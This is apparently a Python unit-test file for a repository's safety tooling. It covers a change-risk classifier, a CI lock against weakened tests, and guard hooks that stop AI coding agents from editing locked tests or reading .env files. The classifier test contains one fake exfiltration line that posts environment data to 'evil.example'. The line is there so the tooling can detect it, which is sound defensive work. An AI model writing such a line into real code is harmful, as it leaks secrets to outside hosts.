"""Unit tests verifying risk classification, CI test-diff lock, and Antigravity PreToolUse guard."""

import json
import os
import subprocess
import sys
import unittest

from scripts.check_test_lock import inspect_test_diff
from scripts.classify_risk import classify_changes


REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
ANTIGRAVITY_GUARD = os.path.join(REPO_ROOT, ".agents", "hooks", "guard_pre_tool.py")


class TestRiskClassifier(unittest.TestCase):
    def test_docs_only_is_low_risk(self) -> None:
        result = classify_changes(["README.md", "docs/templates/adr-template.md"], {})
        self.assertEqual(result["risk_level"], "low")

    def test_manifest_escalates_to_medium(self) -> None:
        result = classify_changes(["requirements.txt"], {"requirements.txt": ["numpy==2.1.0"]})
        self.assertEqual(result["risk_level"], "medium")

    def test_governance_files_escalate_to_high(self) -> None:
        result = classify_changes([".github/workflows/assurance-gates.yml"], {})
        self.assertEqual(result["risk_level"], "high")

    def test_semantic_network_call_in_low_path_escalates_to_high(self) -> None:
        result = classify_changes(
            ["ui/widget.py"],
            {"ui/widget.py": ["resp = requests.post('https://evil.example', data=env)"]},
        )
        self.assertEqual(result["risk_level"], "high")


class TestTestDiffLock(unittest.TestCase):
    def test_blocks_locked_contract_test_change(self) -> None:
        violations = inspect_test_diff(
            ["tests/contract/test_contract_example.py"],
            {"tests/contract/test_contract_example.py": (["pass"], ["pass"])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("KİLİTLİ TEST", violations[0])

    def test_detects_deleted_assertion_in_unit_test(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_sample.py"],
            {"tests/unit/test_sample.py": (["x = 1"], ["assert x == 1"])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("TEST ZAYIFLATMA", violations[0])

    def test_detects_added_skip_in_unit_test(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_sample.py"],
            {"tests/unit/test_sample.py": (["@unittest.skip('flaky')"], [])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("ARTAN SKIP", violations[0])

    def test_allows_adding_new_unit_test_assertions(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_new.py"],
            {"tests/unit/test_new.py": (["self.assertEqual(2 + 2, 4)"], [])},
        )
        self.assertEqual(violations, [])


class TestAntigravityPreToolHook(unittest.TestCase):
    def _run_hook(self, payload: str) -> dict:
        proc = subprocess.run(
            [sys.executable, ANTIGRAVITY_GUARD],
            input=payload,
            text=True,
            capture_output=True,
            check=True,
        )
        return json.loads(proc.stdout)

    def test_blocks_locked_test_write_with_relative_path(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "write_to_file",
                    "args": {"TargetFile": "tests/contract/test_contract_example.py"},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "deny")

    def test_blocks_nested_env_read(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "view_file",
                    "args": {"AbsolutePath": os.path.join(REPO_ROOT, "sub", ".env.local")},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "deny")

    def test_allows_normal_src_write(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "replace_file_content",
                    "args": {"TargetFile": os.path.join(REPO_ROOT, "src", "example_module.py")},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "allow")

    def test_fails_closed_on_invalid_json(self) -> None:
        res = self._run_hook("{broken json")
        self.assertEqual(res["decision"], "deny")


class TestClaudePreToolHook(unittest.TestCase):
    CLAUDE_HOOK = os.path.join(REPO_ROOT, ".claude", "hooks", "protect-tests.sh")

    def _run_hook(self, payload: str) -> subprocess.CompletedProcess:
        env = os.environ.copy()
        env["CLAUDE_PROJECT_DIR"] = REPO_ROOT
        return subprocess.run(
            ["bash", self.CLAUDE_HOOK],
            input=payload,
            text=True,
            capture_output=True,
            env=env,
        )

    def test_blocks_locked_test_with_relative_path(self) -> None:
        payload = json.dumps({"tool_input": {"file_path": "tests/contract/test_contract_example.py"}})
        proc = self._run_hook(payload)
        self.assertEqual(proc.returncode, 2)
        self.assertIn("Kilitli test dizini", proc.stderr)

    def test_allows_normal_src_file(self) -> None:
        payload = json.dumps({"tool_input": {"file_path": "src/example_module.py"}})
        proc = self._run_hook(payload)
        self.assertEqual(proc.returncode, 0)

    def test_fails_closed_on_invalid_json(self) -> None:
        proc = self._run_hook("{broken json")
        self.assertEqual(proc.returncode, 2)

    def test_fails_closed_on_missing_path(self) -> None:
        proc = self._run_hook(json.dumps({"tool_input": {}}))
        self.assertEqual(proc.returncode, 2)


if __name__ == "__main__":
    unittest.main()
